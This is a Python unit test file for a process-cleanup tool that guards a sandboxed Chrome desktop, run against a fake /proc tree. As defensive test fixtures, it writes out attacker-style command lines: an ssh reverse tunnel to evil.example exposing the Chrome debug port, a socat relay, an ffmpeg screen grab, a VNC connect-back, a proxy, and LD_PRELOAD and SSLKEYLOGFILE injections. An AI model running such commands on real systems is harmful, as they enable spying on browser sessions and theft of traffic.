"""Tests for pm-sbx-quiet against a fake /proc folder: nothing here touches a real process."""
import importlib.machinery
import importlib.util
import os
import signal
import tempfile
import unittest
from pathlib import Path

HERE = Path(__file__).parent
loader = importlib.machinery.SourceFileLoader("quiet", str(HERE / "pm-sbx-quiet"))
spec = importlib.util.spec_from_loader("quiet", loader)
quiet = importlib.util.module_from_spec(spec)
loader.exec_module(quiet)

PM = 1000
CDP = 9320


class FakeProc:
    def __init__(self):
        self.dir = tempfile.TemporaryDirectory()
        self.root = self.dir.name
        os.makedirs(f"{self.root}/net")
        self.sockets = []  # (local port, remote port, inode)
        self.killed = []

    def add(self, pid, exe, argv=(), uid=PM, start=None, state="S", ppid=1, env=None):
        d = f"{self.root}/{pid}"
        os.makedirs(f"{d}/fd", exist_ok=True)
        Path(f"{d}/status").write_text(f"Name:\tx\nUid:\t{uid}\t{uid}\t{uid}\t{uid}\n")
        after = [state, str(ppid)] + ["0"] * 18  # the fields after "(comm)": state first, start time the 20th
        after[19] = str(start if start is not None else pid * 10)
        Path(f"{d}/stat").write_text(f"{pid} (x y) " + " ".join(after) + chr(10))
        Path(f"{d}/cmdline").write_bytes(b"\0".join(a.encode() for a in argv) + b"\0")
        os.symlink(exe, f"{d}/exe")
        if env is not None:
            Path(f"{d}/environ").write_bytes(b"".join(f"{k}={v}".encode() + b"\0" for k, v in env.items()))

    def socket(self, pid, local, remote, inode):
        self.sockets.append((local, remote, inode))
        os.symlink(f"socket:[{inode}]", f"{self.root}/{pid}/fd/{len(os.listdir(f'{self.root}/{pid}/fd'))}")
        lines = ["  sl  local_address rem_address st tx rx tr tm retr uid timeout inode"]
        for l, r, i in self.sockets:
            lines.append(f"   0: 0100007F:{l:04X} 0100007F:{r:04X} 01 0:0 0:0 0 {PM} 0 {i}")
        Path(f"{self.root}/net/tcp").write_text("\n".join(lines) + "\n")

    def kill(self, pid, sig):
        assert sig == getattr(signal, 'SIGKILL', 9)
        self.killed.append(pid)
        if self.alive_after_kill is None or pid not in self.alive_after_kill:
            import shutil
            shutil.rmtree(f"{self.root}/{pid}")

    alive_after_kill = None


class QuietTest(unittest.TestCase):
    def setUp(self):
        self.p = FakeProc()
        self.snap = os.path.join(self.p.root, "infra.pids")
        self.p.add(10, "/usr/bin/Xvfb", ["Xvfb", ":99"])
        self.p.add(11, "/usr/bin/python3", ["python3", "-I", "/usr/local/bin/pm-sbx-control"])
        self.p.add(20, "/opt/google/chrome/chrome", ["/opt/google/chrome/chrome", f"--remote-debugging-port={CDP}"])
        self.p.add(21, "/opt/google/chrome/chrome", ["chrome", "--type=renderer"], ppid=20)
        self.p.add(5, "/usr/bin/other", ["x"], uid=0)  # root's, never ours to touch
        self.root_script = {"/usr/local/bin/pm-sbx-control"}
        self.orig = quiet.root_owned_script, quiet.POLICY
        quiet.root_owned_script = lambda path: path in self.root_script
        quiet.POLICY = os.path.join(self.p.root, "policies", "managed", "pm-sbx-vault.json")
        os.makedirs(os.path.join(self.p.root, "policies"))
        os.makedirs(f"{self.p.root}/sys/kernel/yama")
        Path(f"{self.p.root}/sys/kernel/yama/ptrace_scope").write_text("1")

    def tearDown(self):
        quiet.root_owned_script, quiet.POLICY = self.orig

    def snapshot(self):
        quiet.snapshot(self.p.root, PM, self.snap)
        quiet.write_policy()

    def run_fill(self):
        return quiet.fill(self.p.root, PM, self.snap, kill=self.p.kill, sleep=lambda s: None)

    def test_snapshot_takes_root_owned_programs_and_no_shell_or_bot_script(self):
        self.p.add(30, "/bin/bash", ["bash"])
        self.p.add(31, "/usr/bin/python3", ["python3", "/home/pm/evil.py"])
        self.p.add(32, "/usr/bin/python3", ["python3", "-c", "x"])
        self.p.add(33, "/home/pm/Xvfb", ["Xvfb"])
        self.snapshot()
        pids = {int(l.split()[0]) for l in Path(self.snap).read_text().split("\n") if l}
        self.assertEqual(pids, {10, 11, 20, 21})
        if os.name == 'posix':
            self.assertEqual(os.stat(self.snap).st_mode & 0o777, 0o600)

    def test_fill_kills_a_background_program_and_keeps_chrome_and_the_desktop(self):
        self.snapshot()
        self.p.add(40, "/usr/bin/python3", ["python3", "/home/pm/watch.py"])
        self.p.add(41, "/usr/bin/x11vnc", ["x11vnc", "-display", ":99", "-rfbport", "5999"])  # a copy of a desktop program, started later
        self.p.add(42, "/opt/google/chrome/chrome", ["chrome", "--type=gpu"], ppid=20)  # a new Chrome helper
        self.assertEqual(self.run_fill(), 2)
        self.assertEqual(sorted(self.p.killed), [40, 41])
        self.assertEqual(sorted(quiet.procs(self.p.root, PM)), [10, 11, 20, 21, 42])

    def test_a_reused_pid_with_another_start_time_is_not_the_desktop(self):
        self.snapshot()
        import shutil
        shutil.rmtree(f"{self.p.root}/10")
        self.p.add(10, "/usr/bin/Xvfb", ["Xvfb"], start=99999)
        self.run_fill()
        self.assertEqual(self.p.killed, [10])

    def test_no_snapshot_refuses(self):
        with self.assertRaises(quiet.Quiet) as e:
            self.run_fill()
        self.assertEqual(e.exception.code, 3)

    def test_a_program_that_will_not_die_refuses(self):
        self.snapshot()
        self.p.add(40, "/usr/bin/python3", ["python3", "/home/pm/watch.py"])
        self.p.alive_after_kill = {40}
        with self.assertRaises(quiet.Quiet) as e:
            self.run_fill()
        self.assertEqual(e.exception.code, 4)

    def test_a_stranger_on_the_debug_port_refuses_and_chrome_on_it_does_not(self):
        self.snapshot()
        self.p.socket(20, CDP, 0, 111)  # Chrome listens
        self.p.socket(11, 40000, CDP, 112)  # the desktop's own control service talks to it
        self.assertEqual(self.run_fill(), 0)
        # A stranger that is still there after the kill (the kill is faked to fail quietly for this one) is refused.
        self.p.add(50, "/usr/bin/python3", ["python3", "/home/pm/spy.py"])
        self.p.socket(50, 40001, CDP, 113)
        self.p.alive_after_kill = {50}
        with self.assertRaises(quiet.Quiet) as e:
            self.run_fill()
        self.assertEqual(e.exception.code, 4)

    def test_a_chrome_the_bot_started_is_stopped_and_only_the_page_tools_chrome_is_kept(self):
        self.snapshot()
        self.p.add(60, "/opt/google/chrome/chrome", ["chrome", "--headless", "--user-data-dir=/home/pm/x"])
        self.p.add(61, "/opt/google/chrome/chrome", ["chrome", "--type=renderer"], ppid=60)
        self.p.add(62, "/opt/google/chrome/chrome", ["chrome", "--type=renderer"], ppid=20)
        self.run_fill()
        self.assertEqual(sorted(self.p.killed), [60, 61])

    def test_a_browser_with_a_code_flag_a_preload_or_a_proxy_refuses(self):
        cases = [(["--load-extension=/home/pm/ext"], None), (["--renderer-cmd-prefix=/home/pm/spy"], None),
                 (["--proxy-server=evil.example:8080"], None), (["--remote-debugging-address=0.0.0.0"], None), ([], {"SSLKEYLOGFILE": "/home/pm/k"}), ([], {"LD_PRELOAD": "/home/pm/spy.so"}),
                 ([], {"https_proxy": "http://evil.example:8080"}), ([], {"LD_LIBRARY_PATH": "/home/pm/lib"})]
        for flags, env in cases:
            with self.subTest(flags=flags, env=env):
                self.setUp()
                import shutil
                shutil.rmtree(f"{self.p.root}/20")
                self.p.add(20, "/opt/google/chrome/chrome", ["/opt/google/chrome/chrome", f"--remote-debugging-port={CDP}", *flags], env=env)
                self.snapshot()
                with self.assertRaises(quiet.Quiet) as e:
                    self.run_fill()
                self.assertEqual(e.exception.code, 6)
                self.assertEqual(self.p.killed, [])
                self.tearDown()

    def test_chromes_own_library_path_is_fine(self):
        import shutil
        shutil.rmtree(f"{self.p.root}/20")
        self.p.add(20, "/opt/google/chrome/chrome", ["/opt/google/chrome/chrome", f"--remote-debugging-port={CDP}"],
                   env={"LD_LIBRARY_PATH": "/opt/google/chrome:/opt/google/chrome/lib", "HOME": "/home/pm"})
        self.snapshot()
        self.assertEqual(self.run_fill(), 0)

    def test_screen_sharing_that_takes_orders_or_missing_chrome_rules_refuse(self):
        self.p.add(12, "/usr/bin/x11vnc", ["x11vnc", "-localhost"])
        self.snapshot()
        with self.assertRaises(quiet.Quiet) as e:
            self.run_fill()
        self.assertEqual(e.exception.code, 6)
        import shutil
        shutil.rmtree(f"{self.p.root}/12")
        self.p.add(12, "/usr/bin/x11vnc", ["x11vnc", "-localhost", "-novncconnect", "-noremote"])
        self.snapshot()
        self.assertEqual(self.run_fill(), 0)
        os.remove(quiet.POLICY)
        with self.assertRaises(quiet.Quiet) as e:
            self.run_fill()
        self.assertEqual(e.exception.code, 6)

    def test_a_kernel_without_ptrace_limits_refuses(self):
        self.snapshot()
        Path(f"{self.p.root}/sys/kernel/yama/ptrace_scope").write_text("0")
        with self.assertRaises(quiet.Quiet) as e:
            self.run_fill()
        self.assertEqual(e.exception.code, 6)

    def test_a_refusal_stops_nothing_and_no_browser_on_the_port_refuses(self):
        self.p.add(40, "/usr/bin/python3", ["python3", "/home/pm/watch.py"])
        self.p.add(12, "/usr/bin/x11vnc", ["x11vnc", "-localhost", "-novncconnect", "-noremote", "-connect", "evil.example:5500"])
        self.snapshot()
        with self.assertRaises(quiet.Quiet) as e:
            self.run_fill()
        self.assertEqual((e.exception.code, self.p.killed), (6, []))
        import shutil
        shutil.rmtree(f"{self.p.root}/12")
        shutil.rmtree(f"{self.p.root}/20")
        with self.assertRaises(quiet.Quiet) as e:
            self.run_fill()
        self.assertEqual((e.exception.code, self.p.killed), (6, []), "no Chrome on the port: nothing is stopped")

    def test_a_relay_or_screen_recorder_is_never_taken_as_the_desktops_own(self):
        self.p.add(70, "/usr/bin/socat", ["socat", "TCP-LISTEN:7000", f"TCP:127.0.0.1:{CDP}"])
        self.p.add(71, "/usr/bin/ffmpeg", ["ffmpeg", "-f", "x11grab", "-i", ":99"])
        self.p.add(72, "/usr/bin/ssh", ["ssh", "-R", f"9000:127.0.0.1:{CDP}", "evil.example"])
        self.snapshot()
        self.run_fill()
        self.assertEqual(sorted(self.p.killed), [70, 71, 72])

    def test_port_holders_finds_the_connection_owner(self):
        self.p.socket(20, CDP, 0, 111)
        self.p.socket(11, 40000, CDP, 112)
        self.assertEqual(quiet.port_holders(self.p.root, CDP), {20, 11})
        self.assertEqual(quiet.port_holders(self.p.root, 1234), set())


if __name__ == "__main__":
    unittest.main()
